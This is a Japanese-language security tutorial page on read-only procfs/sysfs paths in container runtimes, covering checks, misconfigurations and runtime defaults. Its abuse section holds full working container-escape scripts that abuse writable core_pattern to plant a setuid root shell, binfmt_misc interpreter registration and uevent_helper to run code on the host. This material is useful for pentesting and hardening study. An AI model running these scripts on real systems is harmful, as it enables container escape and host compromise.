# <span class="translation-source-anchor" id="read-only-system-paths"></span>読み取り専用のシステムパス

{{#include ../../../../banners/hacktricks-training.md}}

読み取り専用のシステムパスは、マスクされたパスとは別の保護機能です。パスを完全に隠すのではなく、ランタイムはパスを公開しつつ、読み取り専用でマウントします。これは、読み取りアクセスは許容できる、あるいは運用上必要でも、書き込みは危険すぎる場合がある、procfsやsysfsの特定の場所で一般的です。

目的は明快です。多くのカーネルインターフェースは、書き込み可能になると危険性が大きく高まります。読み取り専用マウントですべての偵察価値がなくなるわけではありませんが、侵害されたワークロードがそのパスを通じて、カーネルに関わるファイルを改変するのを防ぎます。

## <span class="translation-source-anchor" id="操作"></span><span class="translation-source-anchor" id="operation"></span>動作

ランタイムは、proc/sysビューの一部を読み取り専用に設定することがよくあります。ランタイムやホストによって異なりますが、次のようなパスが含まれる場合があります。

- `/proc/sys`
- `/proc/sysrq-trigger`
- `/proc/irq`
- `/proc/bus`

実際の一覧は異なりますが、仕組みは同じです。必要な箇所は見えるようにし、デフォルトでは変更を禁止します。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="lab"></span>実習

Dockerで宣言された読み取り専用パスの一覧を確認します。

```bash
docker inspect <container> | jq '.[0].HostConfig.ReadonlyPaths'
```

コンテナ内からマウントされたproc/sysビューを確認します。

```bash
mount | grep -E '/proc|/sys'
find /proc/sys -maxdepth 2 -writable 2>/dev/null | head
find /sys -maxdepth 3 -writable 2>/dev/null | head
```

## <span class="translation-source-anchor" id="security-impact"></span>セキュリティへの影響

読み取り専用のシステムパスは、ホストに影響を及ぼすさまざまな不正利用の余地を狭めます。攻撃者がprocfsやsysfsを調べられる場合でも、そこへの書き込みができなければ、カーネルのチューナブル設定、クラッシュハンドラー、モジュール読み込み用ヘルパー、その他の制御インターフェースを直接変更する経路の多くが使えなくなります。情報が露出する可能性は残りますが、情報開示からホストへの影響に至るまでのハードルは高くなります。

## <span class="translation-source-anchor" id="misconfigurations"></span>設定ミス

主な誤りとしては、機密性の高いパスのマスクを解除したり、読み書き可能で再マウントしたりすること、書き込み可能なバインドマウントでホストのproc/sysの内容を直接公開すること、あるいは、より安全なランタイムのデフォルト設定を実質的に回避する特権モードを使用することが挙げられます。Kubernetesでは、`procMount: Unmasked`と特権ワークロードは、procの保護が弱い設定と併用されることがよくあります。<sup>[[2]](#references)</sup> もう一つよくある運用上の誤りは、ランタイムが通常これらのパスを読み取り専用で マウントするため、すべてのワークロードがそのデフォルト設定を引き継いでいると思い込むことです。

## <span class="translation-source-anchor" id="abuse"></span>悪用

保護が不十分な場合は、まず書き込み可能なproc/sysエントリーを探します。

```bash
find /proc/sys -maxdepth 3 -writable 2>/dev/null | head -n 50   # Find writable kernel tunables reachable from the container
find /sys -maxdepth 4 -writable 2>/dev/null | head -n 50        # Find writable sysfs entries that may affect host devices or kernel state
```

書き込み可能なエントリーがある場合、優先して確認すべきパスは次のとおりです。

```bash
cat /proc/sys/kernel/core_pattern 2>/dev/null        # Crash handler path; writable access can lead to host code execution after a crash
cat /proc/sys/kernel/modprobe 2>/dev/null            # Kernel module helper path; useful to evaluate helper-path abuse opportunities
cat /proc/sys/fs/binfmt_misc/status 2>/dev/null      # Whether binfmt_misc is active; writable registration may allow interpreter-based code execution
cat /proc/sys/vm/panic_on_oom 2>/dev/null            # Global OOM handling; useful for evaluating host-wide denial-of-service conditions
cat /sys/kernel/uevent_helper 2>/dev/null            # Helper executed for kernel uevents; writable access can become host code execution
```

これらのコマンドで明らかになること：

- `/proc/sys`以下の書き込み可能なエントリーは、コンテナが単に調査するだけでなく、ホストのカーネル動作を変更できることを意味する場合がよくあります。
- `core_pattern`は特に重要です。ホスト側から参照されるこの値が書き込み可能だと、パイプハンドラーを設定した後にプロセスをクラッシュさせることで、ホスト上でコードを実行する経路に悪用される可能性があります。
- `modprobe`からは、モジュール読み込み関連の処理でカーネルが使用するヘルパーが分かります。書き込み可能な場合、これは古典的な高価値の標的です。
- `binfmt_misc`は、カスタムインタープリターを登録できるかどうかを示します。登録先が書き込み可能であれば、単なる情報漏えいではなく、コード実行の足掛かりになり得ます。
- `panic_on_oom`はホスト全体に関わるカーネルの判断を制御するため、リソース枯渇をホストのサービス拒否につなげるおそれがあります。
- `uevent_helper`は、書き込み可能なsysfsヘルパーパスがホストのコンテキストでのコード実行につながる、最も分かりやすい例の一つです。

注目すべき所見には、本来読み取り専用であるべきホスト側に影響するprocの設定項目やsysfsエントリーが書き込み可能になっているケースがあります。この時点で、ワークロードは制限されたコンテナー内の状態から、カーネルに実質的な影響を及ぼせる状態へと移行しています。

### <span class="translation-source-anchor" id="full-example-core_pattern-host-escape"></span>完全な例：`core_pattern`によるホスト脱出

コンテナー内から`/proc/sys/kernel/core_pattern`に書き込み可能で、その参照先がホストのカーネルビューである場合、クラッシュ後にペイロードを実行するよう悪用できます。

```bash
[ -w /proc/sys/kernel/core_pattern ] || exit 1
overlay=$(mount | sed -n 's/.*upperdir=\([^,]*\).*/\1/p' | head -n1)
cat <<'EOF' > /shell.sh
#!/bin/sh
cp /bin/sh /tmp/rootsh
chmod u+s /tmp/rootsh
EOF
chmod +x /shell.sh
echo "|$overlay/shell.sh" > /proc/sys/kernel/core_pattern
cat <<'EOF' > /tmp/crash.c
int main(void) {
  char buf[1];
  for (int i = 0; i < 100; i++) buf[i] = 1;
  return 0;
}
EOF
gcc /tmp/crash.c -o /tmp/crash
/tmp/crash
ls -l /tmp/rootsh
```

そのパスが実際にホストのカーネルに到達するなら、ペイロードはホスト上で実行され、setuidシェルを残します。

### <span class="translation-source-anchor" id="完全な例-binfmt_misc-の登録"></span><span class="translation-source-anchor" id="full-example-binfmt_misc-registration"></span>完全な例：`binfmt_misc`の登録

`/proc/sys/fs/binfmt_misc/register`に書き込み可能であれば、カスタムインタープリターを登録し、該当するファイルの実行時にコードを実行させることができます。

```bash
mount | grep binfmt_misc || mount -t binfmt_misc binfmt_misc /proc/sys/fs/binfmt_misc
cat <<'EOF' > /tmp/h
#!/bin/sh
id > /tmp/binfmt.out
EOF
chmod +x /tmp/h
printf ':hack:M::HT::/tmp/h:\n' > /proc/sys/fs/binfmt_misc/register
printf 'HT' > /tmp/test.ht
chmod +x /tmp/test.ht
/tmp/test.ht
cat /tmp/binfmt.out
```

ホスト側に影響する書き込み可能な`binfmt_misc`では、カーネルが起動するインタープリター経由でコードが実行されます。

### <span class="translation-source-anchor" id="完全な例-uevent_helper"></span><span class="translation-source-anchor" id="full-example-uevent_helper"></span>完全な例：`uevent_helper`

`/sys/kernel/uevent_helper`に書き込み可能であれば、該当するイベントが発生したときに、カーネルがホスト上のパスにあるヘルパーを呼び出す可能性があります。

```bash
cat <<'EOF' > /tmp/evil-helper
#!/bin/sh
id > /tmp/uevent.out
EOF
chmod +x /tmp/evil-helper
overlay=$(mount | sed -n 's/.*upperdir=\([^,]*\).*/\1/p' | head -n1)
echo "$overlay/tmp/evil-helper" > /sys/kernel/uevent_helper
echo change > /sys/class/mem/null/uevent
cat /tmp/uevent.out
```

これが非常に危険なのは、安全なコンテナー内だけのコンテキストではなく、ホストのファイルシステムの視点からヘルパーのパスが解決されるためです。

## <span class="translation-source-anchor" id="checks"></span>確認項目

これらのチェックでは、想定どおりprocfs/sysfsが読み取り専用で公開されているか、またワークロードが機密性の高いカーネルインターフェースを変更できる状態にあるかを確認します。

```bash
docker inspect <container> | jq '.[0].HostConfig.ReadonlyPaths'   # Runtime-declared read-only paths
mount | grep -E '/proc|/sys'                                      # Actual mount options
find /proc/sys -maxdepth 2 -writable 2>/dev/null | head           # Writable procfs tunables
find /sys -maxdepth 3 -writable 2>/dev/null | head                # Writable sysfs paths
```

注目すべき点：

- 通常、適切に強化されたワークロードでは、書き込み可能なproc/sysエントリーはごくわずかであるべきです。
- 書き込み可能な`/proc/sys`のパスは、通常の読み取りアクセスよりも重大な場合がよくあります。
- ランタイム上ではパスが読み取り専用とされているのに、実際には書き込み可能な場合は、マウントの伝播、バインドマウント、権限設定を慎重に確認してください。

## <span class="translation-source-anchor" id="runtime-defaults"></span>実行時のデフォルト設定

| ランタイム／プラットフォーム | デフォルトの状態 | デフォルトの動作 | よくある手動での弱体化 |
| --- | --- | --- | --- |
| Docker Engine | デフォルトで有効 | Docker は、機密性の高い proc エントリに対するデフォルトの読み取り専用パス一覧を定義しています | ホストの proc/sys マウントを公開する、`--privileged` |
| Podman | デフォルトで有効 | Podman は、明示的に緩和しない限りデフォルトの読み取り専用パスを適用します | `--security-opt unmask=ALL`、広範なホストマウント、`--privileged` |
| Kubernetes | ランタイムのデフォルトを継承 | Pod の設定やホストマウントによって弱められない限り、基盤となるランタイムの読み取り専用パスモデルを使用します | `procMount: Unmasked`、特権ワークロード、書き込み可能なホストの proc/sys マウント |
| Kubernetes 上の containerd / CRI-O | ランタイムのデフォルト | 通常は OCI／ランタイムのデフォルトに依存します | Kubernetes の行と同様。ランタイムを直接設定変更すると、この動作が弱まる可能性があります |

重要なのは、読み取り専用のシステムパスは通常ランタイムのデフォルトとして設定されていますが、特権モードやホストのバインドマウントによって簡単に無効化されるという点です。

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [OCIランタイム仕様：Linuxコンテナ設定（maskedPaths / readonlyPaths）](https://github.com/opencontainers/runtime-spec/blob/main/config-linux.md)
- [2] [Kubernetes API リファレンス: Pod v1 (SecurityContext.procMount)](https://kubernetes.io/docs/reference/kubernetes-api/workload-resources/pod-v1/)

{{#include ../../../../banners/hacktricks-training.md}}
